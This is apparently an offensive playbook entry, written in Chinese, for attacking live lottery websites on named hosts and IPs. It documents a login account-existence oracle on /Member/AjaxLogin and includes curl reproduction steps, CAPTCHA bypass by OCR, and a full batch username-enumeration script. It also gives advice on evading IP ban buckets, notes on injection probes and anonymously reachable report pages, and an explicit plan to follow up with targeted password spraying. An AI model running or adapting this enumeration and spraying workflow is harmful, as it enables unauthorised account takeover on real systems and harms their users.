# 旧 IIS/ASP.NET 彩票站群 —— /Member/AjaxLogin 账号存在性 oracle（State=3）

## 0. 指纹与适用面

- 站点：IIS 前置的旧 ASP.NET 彩票站群/后台。本族 vhost 形如 `<品牌码>-lys8.mm5555.co` / `<品牌码>-lys8.cc5555.co`，**源站 IP 会漂移**（实测见过 177.4.34.52、206.119.87.20），现查 DNS/DoH，不要写死。
- 会话：零凭据，只需自建的 `.AspNetCore.Session` Cookie。
- 两个接口：
  - `GET /Free/VCode?_=<ts>` → 200 `image/jpeg` ≈1439B，4 位数字图码
  - `POST /Member/AjaxLogin?_=<ts>` → JSON
- **别套错判据**（同族三套构建，响应 schema 完全不同）：

| 构建 | 不存在账号 | 图码错误 | 存在账号 |
|---|---|---|---|
| **本条目（旧 IIS/ASP.NET）** | `{"State":3,"Msg":"记录不存在"}` 200/182B | `{"State":5,"Msg":"请输入正确的验证码"}` | 未标定（须先做阳性对照） |
| 166test 系 ASP.NET Core | `{"State":-1,...,"Key":"01"}` 200/60B | 文案提示验证码错 | `Key":"99"` + 「还可以登陆N次」 |
| 7357B 构建 | 错误口令统一 `{"State":-1,...}` 200/60B | — | 见同族条目 |

## 1. 前置条件

1. 能访问该 vhost：**必须钉 SNI 与 Host**，裸 IP 直连常 404 或落到默认站。
2. `ddddocr` 能识别该站的 4 位数字图码。
3. 一条尚未进登录失败封禁桶的出口。该族失败会进 IP 封禁桶，403 页可能伪装成「访问地区受限」。
4. 无需任何账号/Token。

## 2. 手工复现（三步定标，约 3 分钟）

```bash
HOST=<vhost>; IP=<源站IP>; JAR=$(mktemp); VC=$(mktemp)

# 2.1 取图码（记 Cookie，图码与 jar 必须配对）
curl -sS -k --noproxy '*' --resolve "$HOST:443:$IP" \
     -c "$JAR" -b "$JAR" \
     "https://$HOST/Free/VCode?_=$(date +%s)" -o "$VC" \
     -w 'meta: %{http_code} %{size_download} %{content_type}\n'
# 实测: 200 1439 image/jpeg

CODE=$(python -c "import ddddocr,sys;print(''.join(c for c in ddddocr.DdddOcr(show_ad=False).classification(open(sys.argv[1],'rb').read()) if c.isdigit())[:4])" "$VC")
echo "code=$CODE"        # 实测: 7341

# 2.2 投一个不存在的账号
curl -sS -k --noproxy '*' --resolve "$HOST:443:$IP" \
     -c "$JAR" -b "$JAR" -X POST "https://$HOST/Member/AjaxLogin?_=1" \
     -H 'X-Requested-With: XMLHttpRequest' \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     --data-urlencode 'account=zz9q7x2none1' \
     --data-urlencode 'password=x' \
     --data-urlencode "code=$CODE" \
     --data-urlencode 'mfacode=' -i
```

实测回显（2026-11-06，177.4.34.52:443）：

```
HTTP/1.1 200 OK            (182 字节)
{"State":3,"Msg":"记录不存在","Url":"/Home/Indexx","LoginInfo":{"PreviousIP":null,"CurrentIP":null,"ValidType":0,"LastWeekNewChildAccountCount":0,"ThisWeekNewChildAccountCount":0}}
```

```bash
# 2.3 阴性对照：同一个账号、同一 jar，只把图码换成错的
#     目的：证明 State=3 不是「图码错误」的另一种写法
curl ... --data-urlencode 'code=0000' ...
```

实测回显：

```json
{"State":5,"Msg":"请输入正确的验证码","Url":"/Home/Indexx", ...}
```

## 3. 判据

| 现象 | 判定 |
|---|---|
| 200 / 182B / `"State":3` / `Msg` 含「记录不存在」 | **账号不存在**（本条目 oracle 命中） |
| `"State":5` / 「请输入正确的验证码」 | **图码未通过**：OCR 错/过期/Cookie 没配对 → 重取图重发，**不计入任何结论** |
| 出现会话 Set-Cookie | 口令命中（本路径非枚举目的，另行处置） |
| 其它 State / 非 JSON / HTML 登录页 | 换错构建或未钉到真 vhost，先重新标定 |

**核心前提**：State=3 只有在图码已通过校验时才有意义。所以每次换新环境都必须先跑 2.3 的 `code=0000` 阴性对照，确认 State=5 分支真实存在，再采信 State=3。

## 4. 批量枚举脚本

```bash
#!/usr/bin/env bash
# ajaxlogin_state3_enum.sh
# 用法: ./ajaxlogin_state3_enum.sh <host> <ip> <names.txt>
set -u
HOST=$1; IP=$2; LIST=$3
JAR=$(mktemp); VC=$(mktemp); INTERVAL=${INTERVAL:-2}; EVERY=${EVERY:-5}; PASS=${PASS:-x}

ocr() {
  python -c "import ddddocr,sys;print(''.join(c for c in ddddocr.DdddOcr(show_ad=False).classification(open(sys.argv[1],'rb').read()) if c.isdigit())[:4])" "$1"
}

get_code() {
  curl -sS -k --noproxy '*' --resolve "$HOST:443:$IP" \
       -c "$JAR" -b "$JAR" \
       "https://$HOST/Free/VCode?_=$(date +%s%N)" -o "$VC" \
       -w '%{http_code} %{size_download} %{content_type}' >&2
  ocr "$VC"
}

CODE=$(get_code)
echo "[*] first code=$CODE"

n=0
while IFS= read -r ACC; do
  [ -z "$ACC" ] && continue
  n=$((n+1))
  if [ $((n % EVERY)) -eq 0 ]; then
    CODE=$(get_code); echo "[*] refresh code=$CODE"
    sleep "$INTERVAL"
  fi
  OUT=$(curl -sS -k --noproxy '*' --resolve "$HOST:443:$IP" \
        -c "$JAR" -b "$JAR" -X POST "https://$HOST/Member/AjaxLogin?_=$(date +%s%N)" \
        -H 'X-Requested-With: XMLHttpRequest' \
        -H 'Content-Type: application/x-www-form-urlencoded' \
        --data-urlencode "account=$ACC" \
        --data-urlencode "password=$PASS" \
        --data-urlencode "code=$CODE" \
        --data-urlencode 'mfacode=' \
        -w $'\n__META__ %{http_code} %{size_download}')
  BODY=${OUT%$'\n'__META__*}
  META=${OUT##*__META__ }
  case "$BODY" in
    *'"State":3'*'记录不存在'*) V=NOT_EXISTS ;;
    *'"State":5'*)               V=CAPTCHA_BAD ;;
    *)                           V=OTHER ;;
  esac
  echo "[$V] $ACC $META $BODY"
  sleep "$INTERVAL"
done < "$LIST"
```

注意：`CAPTCHA_BAD` 行必须重发，不能算作「账号存在」或「不存在」。

## 5. 失败时的常见原因

| 症状 | 原因 / 处理 |
|---|---|
| 全部返回 State=5 | OCR 结果不对或图码过期；先人工核对一张图，再确认取图与提交用同一个 Cookie jar |
| 全部返回 State=3，包括已知存在的账号 | 该 vhost 不是这本构建，或 State=3 另有语义 → **先拿一个已知真实账号做阳性对照**，对不上就停 |
| 404 / 证书错误 / 回落到别的站 | 没钉 SNI+Host，或走了远端 DNS 解析（代理用 `socks5://` 不要 `socks5h://`，并配 `--noproxy ""`） |
| 403 / 页面标题「访问地区受限」 | 出口已进登录失败封禁桶 → 换出口 |
| 响应是 HTML 不是 JSON | 路径/大小写不对或该站不是 MVC 路由，确认 `/Member/AjaxLogin` 与 `/Free/VCode` 都 200 再继续 |

## 6. 同批旁证（本环境实测，省后续包）

- `GET /ReportNew/Index1` → 200/16725B、`GET /ReportNew/Index2` → 200/12579B，**匿名可达**（同后台报表页；可作进一步信息收集入口）。
- `POST /ResultHistory/Lotteryresult4User1` 的 `sort` / `order` / `lotteryType` 共 7 种注入载荷全部逐字节返回 29730B 基线 → **该接口本次测试不可注入**，不要重复投入（结果集读取本身见同族条目 `iis-aspnet-lottery-result-history-unauth-json`）。

## 7. 产出与边界

- 产出：任意用户名是否存在。零凭据、且**不存在账号的探测无账号侧消耗**，可大批量。
- 不产出：手机号、邮箱、口令、会话。
- 后续用法：筛出真实账号清单后，再结合同族「表单 `/Member/Login` 失败不进 IP 封禁桶」等条目做定向口令喷洒。注意本族不同构建的 AjaxLogin 通道风控差异很大（有构建 7~9 发即 403，有构建可长跑），打之前先用 2~3 发确认封禁桶阈值。

## 8. 来源

- 任务：task#19（目标 `https://6434046576-xy5.mm555.co/`），finding 979，verdict=verified / status=confirmed。
- 目标实例：`https://27832858-lys8.mm5555.co/Member/AjaxLogin`（源站 177.4.34.52:443）；同构建 `69820165-lys8.mm5555.co`（源站 206.119.87.20）。
- 原始台账：`login_probe.py` / `routes2.txt`。